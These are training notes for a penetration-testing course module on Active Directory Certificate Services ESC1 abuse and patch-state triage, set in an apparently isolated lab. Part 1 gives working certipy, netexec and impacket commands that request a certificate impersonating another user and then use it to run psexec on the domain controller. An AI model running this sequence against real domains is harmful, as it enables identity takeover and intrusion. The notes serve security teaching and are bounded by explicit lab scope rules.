---
id: M10-STUDENT
title: M10 Student Notes
type: student-notes
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre, student]
export: include
last_reviewed: 2026-09-22
tags: [student-notes, active-directory, ad-cs, esc1, certificates, patch-state]
module: M10
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M10 Student Notes

## Module Overview

M10 expands the Active Directory attack-path model beyond the credential, database, and Kerberos ticket material covered in M09. By this point, you have already seen that domain impact can come from credential reuse, credential extraction, directory data exposure, and Kerberos ticket abuse.

This module introduces two additional ways Active Directory environments can fail:

- certificate-based identity trust; and
- patch-state exposure.

M10 focuses on one controlled practical case and one controlled awareness block:

1. AD CS ESC1 as an identity-trust failure.
2. Recent AD-relevant vulnerability examples as a patch-state and hardening briefing.

> [!important]
> The goal is not to become an operator for every Active Directory attack family. The goal is to recognize that Active Directory security depends on more than passwords, group memberships, and obvious misconfigurations.

## Operating Boundary

M10 remains inside the approved LAB-03 environment. Use only the assigned source system, assigned credentials, approved lab targets, and instructor-directed workflow.

M10 does not authorize you to:

- request certificates for arbitrary users;
- test production systems;
- modify certificate templates;
- modify CA settings;
- perform relay attacks;
- perform broad domain exploration;
- establish persistence;
- pivot or tunnel traffic;
- exploit unrelated services; or
- continue after the approved validation action.

> [!danger]
> Certificate material can become authentication material. Treat issued certificates, private keys, PFX files, tickets, and related output as sensitive lab artifacts. Do not paste reusable authentication material into general notes.

## M09 to M10 Transition

M09 showed that domain compromise can result from exposed credential material and forged Kerberos tickets. You observed that passwords are not the only way to authenticate in an Active Directory environment. Hashes, Kerberos keys, tickets, and domain database material can also represent identity control.

M10 extends that idea. Active Directory Certificate Services can issue certificates that are accepted for authentication. If certificate templates are configured incorrectly, a low-privileged user may be able to obtain authentication material for an identity they should not control.

The key shift is:

```text
M09:
Use exposed or forged authentication material.

M10:
Get the environment to issue new authentication material.
```

This distinction is the reason AD CS matters.

## Additional AD Attack-Path Model

Not every Active Directory attack path begins with a password. Some paths depend on object permissions. Some depend on credential material. Some depend on ticket or trust relationships. Some depend on certificate issuance. Others depend on vulnerable domain behavior or patch state.

For M10, use this decision model:

```text
What is the trust mechanism?
What permission or condition makes it unsafe?
What identity or access does it affect?
What is the smallest approved proof?
What evidence is sufficient?
Where does the module stop?
```

| Path type | Example | What it proves |
|---|---|---|
| Credential path | Password, hash, ticket, database material | Existing authentication material can be reused or forged |
| Certificate path | ESC1 | New authentication material can be issued for another identity |
| Vulnerability path | Recent CVE briefing | Patch state, hardening, and exposed services can change whether an attack path exists |
| Operational path | Pivoting, tunneling, persistence | Deferred to M11 |

***

# Part 1 — AD CS and ESC1

## Why Certificates Matter in Active Directory

Certificates are often introduced as a web or encryption topic, but in Active Directory they can also be part of authentication. A certificate can represent a user or computer identity. If domain controllers and related services trust the certificate mapping, certificate-based authentication can become equivalent to logging on as that identity.

In real Active Directory environments, certificates are commonly used for scenarios such as smart card logon, user or device authentication, Wi-Fi or VPN access, device enrollment, and service identity. They are useful because they let the organization issue and trust authentication material through certificate infrastructure instead of relying only on passwords.

For this module, the important point is simple:

```text
A certificate can be identity material.
```

That means AD CS is part of the identity control plane. If the CA or a certificate template issues the wrong certificate to the wrong requester, the result is not just a PKI problem. It can become an Active Directory access problem.

## What AD CS Adds to the Attack-Path Model

Before M10, you worked through paths where you had to discover, capture, extract, crack, reuse, or forge authentication material. AD CS introduces a different risk: the infrastructure may issue usable authentication material on request.

This is why AD CS often surprises students. The requester may not need the target user’s password. The requester may not need the target user’s hash. The requester may not need to forge a Kerberos ticket from previously extracted keys. If the template is wrong, the CA can issue a certificate that maps to the target identity.

Use this mental model:

```text
Password path:
I know the secret.

Hash path:
I have password-derived material.

Ticket path:
I have material to request or forge Kerberos access.

Certificate path:
The environment issued me authentication material.
```

## What “ESC” Means in AD CS Material

When you read AD CS security material, you will often see labels such as `ESC1`, `ESC2`, `ESC3`, and so on. In this context, `ESC` is commonly read as **escalation**. The number identifies a known certificate-related escalation pattern.

Do not read `ESC1` as “escape one” or as the name of a specific exploit tool. It is a classification label. It tells the reader which kind of AD CS trust failure is being discussed.

For this course, you only need this idea:

```text
ESC = a known AD CS escalation pattern.
ESC1 = one specific pattern involving unsafe certificate template enrollment.
```

> [!info]
> M10 does not teach the full ESC family. It uses ESC1 because the relationship between template configuration, enrollment rights, requested identity, and authentication impact is clear enough for an introductory case study.

## ESC1 in One Sentence

ESC1 is a certificate-template misconfiguration where a user who can enroll in a template can supply identity information in the request, and the issued certificate can be used for authentication.

For this module, focus on one controlled failure pattern:

```text
The template lets the wrong requester ask for authentication material for the wrong identity.
```

## The Three Properties You Must Recognize

An ESC1-style issue is not “AD CS exists.” The problem is the combination of specific template conditions.

| Condition | Why it matters |
|---|---|
| The template is authentication-capable | The certificate can be accepted as identity material |
| The requester can supply the identity | The requester can ask for a different identity |
| A low-privileged principal can enroll | The wrong user can obtain the certificate |

> [!warning]
> A certificate template is not dangerous simply because it exists. The risk comes from what it allows, who can use it, and how the issued certificate can be used.

## LAB-03 M10 Setup

For M10, the AD CS lab state is already present in LAB-03. The template and supporting objects are intentionally present but not introduced until this module.

The M10 setup includes:

```text
CODEC-M10-Cert-Users
m10.certuser
CODEC-M10
```

The naming is intentionally different from the rest of the LAB-03 scenario naming style. These are course-control objects, not normal scenario users or business identities.

The intended requester is:

```text
m10.certuser
```

The approved primary validation identity is:

```text
g.fring
```

The optional instructor-directed comparison identity is:

```text
j.pinkman
```

`g.fring` is used as the primary validation identity because the account represents a high-value scenario identity and is protected by a long, strong, non-dictionary password. Your instructor may explain why this password is not a realistic cracking target in the course timeframe.

The intended lesson is:

```text
m10.certuser does not know g.fring's password.
m10.certuser does not crack g.fring's hash.
m10.certuser does not reuse g.fring's existing credential material.
Instead, the certificate infrastructure issues authentication material that can represent g.fring.
```

> [!important]
> Use only the identities assigned by the instructor. For the core M10 proof, that means `g.fring` as the primary target identity. `j.pinkman` is used only if the instructor explicitly directs the comparison.

## Why `g.fring` Is Used for Validation

Earlier modules required several practical steps to understand identity, access, credentials, and domain impact. You saw that reaching or using a meaningful domain identity normally requires enumeration, credential handling, interpretation, and validation.

M10 intentionally contrasts that effort with certificate-based identity issuance.

The learning point is not that `g.fring` is special. The learning point is that a controlled low-privileged requester can use a misconfigured certificate template to obtain authentication material for an identity whose password they do not know and cannot realistically crack.

The intended conclusion is:

```text
We did not know g.fring's password.
We did not crack g.fring's hash.
We did not reuse g.fring's existing credential material.
We did not forge a ticket from M09 material.
The certificate infrastructure issued authentication material that allowed us to act as g.fring.
```

The optional comparison identity is:

```text
j.pinkman
```

That comparison, if directed, reinforces that the issue is not tied to one account. If the template allows the requester to supply identity information, the problem is broader than `g.fring`.

The key message is:

```text
ESC1 is not about one weak password.
ESC1 is about unsafe identity issuance.
```

## ESC1 Practical Workflow Overview

The practical sequence is deliberately narrow.

```text
1. Confirm the assigned requester identity.
2. Identify the assigned certificate template.
3. Confirm the template risk properties.
4. Request certificate material for the approved identity.
5. Use the issued certificate for one approved validation action.
6. Record evidence.
7. Stop.
```

The assigned requester is:

```text
m10.certuser
```

The approved primary target identity is:

```text
g.fring
```

The optional instructor-directed comparison identity is:

```text
j.pinkman
```

Students must not request certificates for arbitrary users.

Students must not target `Administrator`, `krbtgt`, service accounts, unrelated scenario users, or any identity not assigned by the instructor.

Students must not continue into additional enumeration, workstation exploration, persistence, pivoting, relay, template modification, CA modification, or unrelated AD CS paths.

> [!important]
> The goal is to prove the trust failure once, explain the impact, collect evidence, and stop.

## Student Workflow

### 1. Confirm requester context

```bash
nxc smb 10.10.10.10 -d lospollos.local -u m10.certuser -p 'P@ssw0rd123!'
```

Expected interpretation:

```text
The requester is m10.certuser.
The requester is not the target identity.
The requester is only approved for the M10 certificate workflow.
```

You should understand the difference between the account performing the request and the identity represented by the issued certificate.

The requester is:

```text
m10.certuser
```

The target identity is:

```text
g.fring
```

This distinction is central to the module.

### 2. Review the template

Find vulnerable template:
```bash
certipy-ad find \
  -u 'm10.certuser@lospollos.local' \
  -p 'P@ssw0rd123!' \
  -dc-ip 10.10.10.10 \
  -target lospollos.local \
  -ns 10.10.10.10 \
  -vulnerable
```

In case of resolution error:
```bash
sudo bash -c 'cat > /etc/resolv.conf <<EOF
nameserver 10.10.10.10
search lospollos.local
EOF'
```

Display the template:
```bash
cat 20260922063713_Certipy.txt
```

Identify:

- the template name is `CODEC-M10`;
- the template is authentication-capable;
- the requester can supply identity information in the request;
- enrollment is available to the controlled M10 group;
- the template does not require manager approval for this lab workflow; and
- the template does not require authorized signatures for this lab workflow.

Evidence should record template properties, not raw secrets.

The expected interpretation is:

```text
The certificate template allows a controlled low-privileged requester to obtain authentication-capable certificate material for a supplied identity.
```

### 3. Request certificate for approved identity

Find Domain SID

```bash
nxc ldap 10.10.10.10 -d lospollos.local -u w.white -p "Password1" --get-sid
```

Find RID (relative identifier) for our target:
```bash
impacket-samrdump lospollos.local/m10.certuser:'P@ssw0rd123!'@10.10.10.10
```

Example RIDs
```text
Found user: Administrator, uid = 500
Found user: Guest, uid = 501
Found user: krbtgt, uid = 502
Found user: g.fring, uid = 1103
Found user: superlab_svc, uid = 1104
Found user: w.white, uid = 1105
Found user: j.pinkman, uid = 1106
Found user: svc_printer, uid = 1109
Found user: ehrmantraut, uid = 1113
Found user: super.admin, uid = 1114
Found user: m10.certuser, uid = 1116
```

Construct final target SID:
```
DOMAIN SID + RID
```

Request Certificate (ESC1 + SID)
```bash
certipy-ad req \
  -u 'm10.certuser@lospollos.local' \
  -p 'P@ssw0rd123!' \
  -dc-ip 10.10.10.10 \
  -dc-host HERMANOS-DC.lospollos.local \
  -target HERMANOS-DC.lospollos.local \
  -ca 'lospollos-HERMANOS-DC-CA' \
  -template 'CODEC-M10' \
  -upn 'g.fring@lospollos.local' \
  -sid 'S-1-5-21-2146669661-3929778639-2536249391-1103' \
  -debug
```

Approved primary identity:

```text
g.fring
```

Optional instructor comparison identity:

```text
j.pinkman
```

Expected result:

```text
The requester obtains certificate material that can be used for certificate-based authentication as the approved identity.
```

The requester did not obtain `g.fring`'s password. The requester did not crack `g.fring`'s hash. The requester caused the certificate infrastructure to issue new authentication material that represents `g.fring`.

### 4. Use certificate-based authentication

Authenticate using certificate:
```bash
certipy-ad auth -pfx g.fring.pfx -dc-ip 10.10.10.10 
```

Netexec with pfx:
```bash
nxc smb 10.10.10.10 \
  -d lospollos.local \
  -u g.fring \
  --pfx-cert g.fring.pfx \
  --kdcHost 10.10.10.10
```

Expected interpretation:

```text
The authentication context reflects the requested identity, not the original low-privileged requester.
```

Verify the resulting identity context carefully. The evidence must show that the authenticated identity is the approved target identity, not simply that a command completed successfully.

The expected identity context is:

```text
g.fring
```

### 5. Perform one approved validation action

Use TGT:
```bash
export KRB5CCNAME=g.fring.ccache
impacket-psexec -k -no-pass -dc-ip 10.10.10.10 hermanos-dc.lospollos.local
```

The validation action should prove identity impact without expanding the exercise.

The action should demonstrate that you obtained a meaningful `g.fring` authentication context, but it should not become a post-exploitation exercise. M10 is about certificate-based identity issuance, not pivoting, persistence, broad workstation access, or additional compromise.

Good evidence answers:

- What account requested the certificate?
- What certificate template was used?
- What identity was requested?
- What validation target was used?
- What proved the resulting identity context?
- Why is this materially different from password cracking?
- Why is this materially different from hash reuse?
- Why is this materially different from M09 ticket forgery?
- Where did you stop?

The final student interpretation should be:

```text
m10.certuser was able to obtain authentication material for g.fring through a misconfigured certificate template, without knowing or cracking g.fring's password.
```

### Optional instructor comparison: `j.pinkman`

```bash
certipy-ad req \
  -u 'm10.certuser@lospollos.local' \
  -p 'P@ssw0rd123!' \
  -dc-ip 10.10.10.10 \
  -dc-host HERMANOS-DC.lospollos.local \
  -target HERMANOS-DC.lospollos.local \
  -ca 'lospollos-HERMANOS-DC-CA' \
  -template 'CODEC-M10' \
  -upn 'j.pinkman@lospollos.local' \
  -sid 'S-1-5-21-2146669661-3929778639-2536249391-1106' \
  -debug
```

This comparison is optional and instructor-directed. Its purpose is to show that the issue is not limited to `g.fring`.

Expected interpretation:

```text
The risk is not that one specific account was weak.
The risk is that the certificate template allowed identity selection.
```

Do not turn the comparison into a second full practical exercise unless the instructor directs it.

## ESC1 Stop Condition

Stop after the approved validation action.

Do not continue to collect additional certificates, test additional identities, enumerate unrelated AD CS paths, modify templates, modify CA settings, or use the resulting access for M11-style activity.

The approved M10 endpoint is:

```text
Certificate-based authentication as g.fring was demonstrated, evidenced, explained, and stopped.
```

## What This Proves

A successful ESC1 validation proves that the certificate template can issue authentication material for an identity selected by the requester. In the LAB-03 scenario, `m10.certuser` should not naturally become `g.fring`. If the workflow succeeds, the issue is not simply one user or one command. The issue is that the certificate trust path allows identity substitution.

Summarize the result like this:

```text
A low-privileged requester obtained certificate-based authentication as an approved higher-value identity through a misconfigured certificate template.
```

## What This Does Not Prove

A successful ESC1 validation does not mean you are authorized to:

- request certificates for any identity you choose;
- target `Administrator`;
- target service accounts;
- enumerate every template;
- perform relay attacks;
- modify CA settings;
- persist certificate material;
- pivot to other hosts;
- continue into broad post-exploitation.

The approved proof is enough.

> [!important]
> The value of M10 is understanding the trust failure. The goal is not to collect as many certificates as possible.

## ESC1 Evidence Standard

Record:

| Evidence field | Required value |
|---|---|
| Source system | Approved student source system |
| Requester | `m10.certuser` |
| Template | `CODEC-M10-UserAuth` |
| Requested identity | `g.fring` or instructor-approved identity |
| Validation target | Instructor-approved LAB-03 target |
| Result | Success, failure, or controlled partial result |
| Sensitive artifact reference | File path or placeholder reference only |
| Interpretation | Why this proves certificate-based identity substitution |
| Stop note | Confirmation that no further action was taken |

Do not paste private keys, PFX contents, certificate blobs, reusable tokens, tickets, or credential material into general notes.

## ESC1 Common Misconceptions

> [!warning]
> ESC1 does not mean the CA is “fully owned.” It means a template permits unsafe certificate issuance.

> [!warning]
> ESC1 does not automatically mean “Domain Admin.” It means the requester may obtain authentication material for the identity they request. The impact depends on the requested identity.

> [!warning]
> AD CS is not just web certificates. In Active Directory, certificates can participate in authentication and identity trust.

> [!tip]
> Use this phrase: AD CS can become an identity factory when templates are misconfigured.

***

# Part 2 — Patch-State Awareness

## Why Part 2 Is Informational

The second half of M10 deliberately moves from hands-on execution to patch-state awareness. The course already gives you a strong practical win through ESC1. The next learning outcome is different: understand that some AD-relevant attack paths are controlled by software version, patch state, service exposure, hardening settings, and vendor mitigations.

This section does not provide an exploit walkthrough. It does not ask you to downgrade systems, install vulnerable builds, run public proof-of-concept code, or reproduce historical CVEs. Instead, it teaches you how to read modern vulnerability examples and explain why they matter to Active Directory security.

> [!important]
> A failed exploit attempt against a patched lab system is not a failed lesson. It is the lesson. Patch state changes exploitability.

## Why M10 Does Not Force a Second Exploit Demo

A practical vulnerability demonstration is useful only when the lab can support it safely and consistently. Some historical AD-related exploits require older operating systems, missing patches, special service states, fragile timing, or configuration changes that would damage the rest of LAB-03.

M10 should not weaken the domain controller or introduce heavy lab modifications just to make a famous exploit work. That would teach the wrong operational habit. In real assessments, you often need to explain that a known exploit is not applicable because the target is patched, hardened, not exposed, or missing a required precondition.

The M10 delivery model is:

```text
Hands-on:
ESC1 controlled validation.

Briefing:
Recent AD-relevant vulnerabilities and patch-state reasoning.

No demo:
Historical or modern exploit paths that would require unsafe or unrealistic lab changes.
```

## Patch-State Mental Model

Patch-state analysis starts with a simple question:

```text
Does this environment still have the vulnerable condition?
```

Avoid selecting an exploit by name alone. A CVE title, blog post, or tool option is not enough. The environment must match the vulnerability’s affected component, version range, exposure condition, authentication requirement, and mitigation state.

Use this model:

```text
Component:
What product, service, or protocol is affected?

Exposure:
Can the relevant interface be reached from the approved source?

Precondition:
What version, role, configuration, or user state is required?

Impact:
What could happen if the condition is present?

Patch or hardening:
What update, mitigation, registry setting, service change, or policy reduces the risk?

Evidence:
What observation supports the conclusion without running an uncontrolled exploit?
```

> [!tip]
> Patch-state work is evidence work. The answer is not “run exploit.” The answer is “prove whether the condition applies.”

## Misconfiguration Path Versus Vulnerability Path

| Question | Misconfiguration path | Vulnerability-driven path |
|---|---|---|
| What is wrong? | A permission, template, group, policy, or trust rule is unsafe | A product behavior, software defect, patch level, or exposed service state is unsafe |
| What evidence matters? | Configuration state and reachable access path | Affected component, version, role, exposure, mitigation, and patch state |
| What are you proving? | The environment is configured unsafely | The environment may or may not still be vulnerable under current conditions |
| What changes the result? | Permissions or configuration | Vendor updates, cumulative updates, mitigations, hardening, service exposure, or unsupported software |
| What is the risk of over-teaching? | Tool sprawl and unnecessary chains | CVE-chasing, brittle demos, unsafe downgrades, and exploit execution without evidence |

## How to Read a CVE Without Turning It Into a Tool Exercise

A useful CVE briefing answer includes:

| Field | Student interpretation |
|---|---|
| CVE or name | The tracking identifier, or the public name if no CVE exists yet |
| Affected component | The product, service, protocol, or feature involved |
| Impact type | Remote code execution, elevation of privilege, denial of service, security feature bypass, spoofing, or information disclosure |
| Role relevance | Why the issue matters in an AD environment |
| Prerequisites | Authentication, network reachability, local access, physical access, service state, or affected version |
| Patch or mitigation | Update, hardening mode, service disablement, configuration change, or compensating control |
| Evidence | What the assessor can safely collect without exploit execution |
| Course boundary | Whether it is practical, demonstration-only, reference-only, or excluded |

> [!warning]
> CVSS score is not a substitute for applicability. A lower-scored vulnerability that applies to the exact environment may matter more than a critical CVE that is already patched or unreachable.

## Recent AD-Relevant Vulnerability Examples

The following examples are used for awareness and discussion. They are not practical execution tasks in this module.

| Case | Component or area | Why it belongs in M10 | Student takeaway |
|---|---|---|---|
| `CVE-2026-41089` | Windows Netlogon on domain controllers | Domain controllers are high-priority patch assets. A flaw in DC-facing services can become domain-impacting even when it is not a password problem. | Patch state on DCs is part of AD security, not a separate server-maintenance issue. |
| `CVE-2025-49716` | Netlogon RPC hardening | Some AD issues affect availability and protocol hardening rather than direct privilege escalation. | Not every important AD vulnerability is a takeover exploit; DC availability and authentication protocol behavior still matter. |
| `CVE-2024-26248` and `CVE-2024-29056` | Kerberos PAC validation | Kerberos behavior changes through updates and enforcement phases. | Authentication security depends on both server and client update state. |
| `CVE-2022-26923` and certificate-based authentication changes | AD CS / certificate mapping | Certificate authentication is patch-sensitive and directly connects to the ESC1 discussion. | AD CS risk is not only template configuration; certificate mapping and DC update state also matter. |
| `CVE-2026-45585` / YellowKey | Windows security feature bypass associated with Nightmare Eclipse public PoC activity | Public PoC release can create patch urgency even when exploitation requires specific access conditions. | Vulnerability triage must consider exposure, physical/local requirements, mitigations, and data-protection assumptions. |
| `CVE-2026-50656` / RoguePlanet | Microsoft Defender / Malware Protection Engine elevation of privilege | Endpoint security components are privileged and must be patched quickly. | Security tooling itself can become part of the attack surface. |
| LegacyHive | Windows User Profile Service public zero-day reporting without an assigned CVE at the time of public reporting | Not every public vulnerability discussion begins with a clean CVE, patch, and vendor advisory. | Track names, advisories, vendor status, detections, and compensating controls when the CVE lifecycle is incomplete. |
| noPac, Zerologon, PrintNightmare | Historical AD-relevant exploit families | These are useful reference anchors, but they are highly dependent on patch state and lab design. | Famous exploit names are not enough; applicability comes from evidence. |

> [!note]
> The purpose of this table is not memorization. The purpose is to practice asking: component, exposure, prerequisite, impact, patch, evidence, and boundary.

## Case Cards

### Netlogon remote code execution

Netlogon is relevant because it is a core domain-controller service. When a serious vulnerability affects domain controllers, the risk is not isolated to a workstation or ordinary member server. It may affect authentication infrastructure and the ability to maintain domain trust.

Student interpretation:

```text
The affected component is on the domain controller.
The impact can affect the domain trust boundary.
Patch state and exposed service reachability decide whether the path exists.
```

Course boundary:

```text
Reference only.
No exploit execution.
No domain-controller downgrade.
No service weakening.
```

### Netlogon RPC hardening

Some AD-relevant vulnerabilities are not direct privilege-escalation stories. They may affect availability, protocol behavior, or compatibility with older software. Netlogon RPC hardening is useful because it shows that updates can introduce enforcement, audit, or compatibility phases.

Student interpretation:

```text
Patch management is not only install-or-not-install.
Some fixes require monitoring, enforcement mode, and compatibility decisions.
```

Course boundary:

```text
Reference only.
No unauthenticated RPC testing.
No service-impact testing.
```

### Kerberos PAC validation changes

Kerberos is central to Active Directory authentication. PAC validation changes are useful in M10 because you have already seen Kerberos ticket abuse in M09. The M10 lesson is that vendor updates can change how authentication data is validated, accepted, logged, or rejected.

Student interpretation:

```text
Kerberos abuse and Kerberos defense both depend on current protocol behavior.
Old assumptions must be checked against patch and enforcement state.
```

Course boundary:

```text
Reference only.
No Kerberos bypass testing.
No attempt to reproduce historical ticket-validation weaknesses.
```

### Certificate-based authentication hardening

This case connects directly back to ESC1. Certificate templates are only one part of AD CS risk. Domain controllers also need to decide how a presented certificate maps to an account.

Student interpretation:

```text
AD CS security is not only about the template.
Authentication mapping and domain-controller hardening also matter.
```

Course boundary:

```text
Reference only.
No certificate mapping experiments unless explicitly prepared by cadre.
No additional AD CS paths beyond ESC1.
```

### YellowKey and public PoC pressure

YellowKey is useful as a briefing example because it shows how a public proof-of-concept can create urgent patch and mitigation decisions. The lesson is not the technical exploitation path. The lesson is triage: what access is required, what systems are affected, what mitigation exists, and what data-protection assumption changed.

Student interpretation:

```text
Exploitability depends on access conditions and mitigations, not only on the headline.
```

Course boundary:

```text
Informational only.
No PoC review.
No boot media activity.
No BitLocker bypass testing.
```

### RoguePlanet and security tooling as attack surface

RoguePlanet is useful because it involves an endpoint security component rather than a classic server service. Students often assume defensive tooling only reduces risk. In practice, privileged security components also need updates, monitoring, and operational ownership.

Student interpretation:

```text
Security tools are privileged software.
Privileged software still needs vulnerability management.
```

Course boundary:

```text
Informational only.
No Defender tampering.
No local privilege-escalation testing.
No endpoint-control bypass.
```

### LegacyHive and incomplete vulnerability lifecycle

LegacyHive is useful because it illustrates a messy real-world situation: public reporting and proof-of-concept discussion can appear before there is a clean CVE, final vendor advisory, or official patch.

Student interpretation:

```text
When the CVE lifecycle is incomplete, track uncertainty explicitly.
```

Course boundary:

```text
Informational only.
No PoC review.
No registry-hive testing.
No local privilege-escalation testing.
```

## Patch-State Triage Exercise — Optional

This section is optional enrichment, not a required defender-course deliverable.

If assigned, choose one or two cases from the briefing table and complete a short triage card for each one.

Each card should answer:

| Field | Required answer |
|---|---|
| Case name or CVE | Which example is being discussed |
| Affected component | Service, protocol, product, or feature |
| AD relevance | Why this matters in a domain environment |
| Impact class | RCE, EoP, DoS, bypass, spoofing, or other |
| Required access | Remote unauthenticated, remote authenticated, local, physical, or unclear |
| Patch / mitigation question | What update, hardening, or condition changes the result |
| Safe evidence | What can be checked without exploit execution |
| Course boundary | Practical, briefing-only, reference-only, or excluded |

> [!example]
> A good answer does not say “run the exploit.” A good answer says which condition must exist, what evidence supports or rejects it, and where the approved course activity stops.

## Patch-State Evidence Standard

For the Part 2 briefing, you do not need exploit output. You need interpretation evidence.

Record:

| Evidence field | Required value |
|---|---|
| Selected case | CVE or public name |
| Affected component | Product, service, protocol, or feature |
| AD relevance | Why it matters to a domain environment |
| Impact type | RCE, EoP, DoS, bypass, spoofing, or other |
| Prerequisite category | Version, role, service, authentication, local access, physical access, or mapping condition |
| Patch / mitigation concept | Update, hardening, enforcement, service control, policy, or compensating control |
| Safe evidence type | Advisory review, version check, configuration review, event/log review, or instructor-provided observation |
| Boundary statement | Why the module does not execute the exploit |

## What Part 2 Proves

Part 2 proves that you can reason about vulnerability-driven AD risk without needing to execute an exploit. That is an important professional skill. Real-world assessors and defenders frequently need to explain why a public exploit does or does not apply to a particular environment.

The key student interpretation is:

```text
Patch state, hardening state, and service exposure decide whether many vulnerability-driven paths exist.
```

A second key interpretation is:

```text
A famous exploit name is not evidence.
Evidence comes from component, version, role, exposure, prerequisite, and mitigation state.
```

## What Part 2 Does Not Cover

M10 Part 2 does not authorize you to:

- download public proof-of-concept exploit code;
- run unaudited exploit repositories;
- downgrade systems;
- disable security updates;
- disable endpoint protection;
- weaken the domain controller;
- test denial-of-service conditions;
- test public zero-days;
- modify Windows recovery, encryption, or endpoint security state;
- run local privilege-escalation tests;
- perform relay, coercion, or broad vulnerability scanning;
- continue into M11-style pivoting, persistence-awareness, or post-access operations.

> [!danger]
> Patch-state awareness is not permission to reproduce public exploits. In this course, Part 2 is briefing, triage, and reporting only.

***

# Method Selection and Comparison

## How to Choose the Right Model

By the end of M10, you should be able to classify an AD attack path by the type of trust failure or vulnerability condition involved.

| Failure type | Example from course | Core question |
|---|---|---|
| Credential misuse | M06/M08 | Can existing credentials or captured material be used? |
| Directory exposure | M09 | Can domain credential material be extracted or interpreted? |
| Ticket abuse | M09 | Can Kerberos trust be forged or misused? |
| Certificate issuance | M10 ESC1 | Can the CA issue identity material incorrectly? |
| Patch-state exposure | M10 vulnerability briefing | Does component, version, role, service exposure, or hardening state create risk? |
| Operational reachability | M11 | Can access be extended through approved pivoting? |

## Practical Decision Checklist

Before validating or briefing any AD attack path, ask:

```text
What is the approved target?
What identity am I using?
What trust mechanism or vulnerable component is involved?
Is this a configuration issue, credential issue, certificate issue, ticket issue, or patch-state issue?
What prerequisite must be true?
What evidence is safe and sufficient?
What action is explicitly prohibited?
Where do I stop?
```

## Required, Demonstration, Reference, Optional, and Excluded Model

Use the course method-classification model to keep M10 bounded.

| Method family | Classification | Reason |
|---|---|---|
| ESC1 controlled validation | Required core | Every student must understand and execute or interpret the approved identity-issuance proof if lab state supports it |
| `j.pinkman` comparison identity | Demonstration / optional expansion | Useful for instructor reinforcement, but not required for every student if time is tight |
| Recent vulnerability briefing | Required core | Every student must understand patch-state reasoning |
| Patch-state triage card | Optional enrichment | Useful when time permits, but M10 is not a defender course |
| Historical CVE exploit execution | Excluded | Would require unsafe downgrades, fragile states, or unnecessary lab changes |
| RBCD | Excluded from M10 | Powerful but conceptually large; not appropriate immediately after AD CS in this module |
| Pivoting and persistence | Excluded from M10 | Owned by M11 |

***

# Evidence and Reporting

M10 evidence must be business-readable. The report should not say only “the command worked.” It should explain what trust boundary failed or what patch-state conclusion was reached.

Good ESC1 finding language:

```text
A controlled low-privileged account was able to obtain certificate-based authentication material for a higher-value domain identity through a vulnerable certificate template.
```

Good patch-state briefing language:

```text
A reviewed vulnerability example showed how affected component, patch state, service exposure, prerequisite access, and mitigation state determine whether an AD-relevant exploit path exists.
```

Good non-applicability language:

```text
The reviewed exploit path was not treated as practical in LAB-03 because the required vulnerable condition was not present or would require unsafe lab modification.
```

Evidence should support conclusions without exposing reusable authentication material or encouraging uncontrolled exploit execution.

***

# M11 Handoff

M10 stops before post-exploitation operations. It proves that additional AD attack paths exist and that you can reason about them safely.

M11 begins where M10 stops:

```text
M10:
What other AD attack paths exist, and what evidence decides whether they apply?

M11:
How do we operate after access exists, especially when reachability is limited?
```

M10 must not teach pivoting, persistence, tunneling, or broad post-exploitation. Those belong in M11.

The M10-to-M11 transition is:

```text
M10 gives students a broader attack-path model.
M11 teaches controlled operations after access exists.
```

***

# Summary

M10 adds two important lessons to the course.

First, AD CS can become an identity-control problem when certificate templates are misconfigured. ESC1 shows that the infrastructure may issue authentication material for identities the requester should not control.

Second, Active Directory impact can also come from vulnerability-driven conditions, but those conditions are not always suitable for hands-on lab execution. Patch state, hardening state, service exposure, role placement, and vendor mitigation all determine whether a public exploit path is actually applicable.

The final takeaway:

```text
Active Directory security is not only about passwords.
It is about every system that can issue, validate, transform, trust, or expose identity.
```

## Self-Check Questions

1. Why is AD CS relevant to Active Directory authentication?
2. What three template conditions make ESC1 meaningful in this module?
3. Why does M10 use `m10.certuser` as the requester?
4. Why is `g.fring` a stronger validation identity than a synthetic account?
5. What does ESC1 prove that M09 ticket forgery did not prove?
6. Why does Part 2 use a patch-state briefing instead of a second exploit demo?
7. What fields should students extract from a CVE or vulnerability advisory?
8. Why is a famous exploit name not enough to prove applicability?
9. What evidence is enough for M10?
10. What actions are deferred to M11?

## Readiness Criteria

You are ready to proceed to M11 when you can:

- explain why certificates can be authentication material;
- identify the ESC1 risk pattern;
- explain why `m10.certuser` authenticating as `g.fring` is significant;
- distinguish certificate issuance from password, hash, and ticket abuse;
- explain why patch state and hardening state affect exploitability;
- read a vulnerability example and identify component, impact, prerequisite, patch or mitigation, and safe evidence;
- explain why M10 does not downgrade or weaken LAB-03 to reproduce historical exploits;
- record evidence without storing reusable authentication material;
- stop after controlled validation or briefing evidence; and
- explain that pivoting and persistence belong to M11.
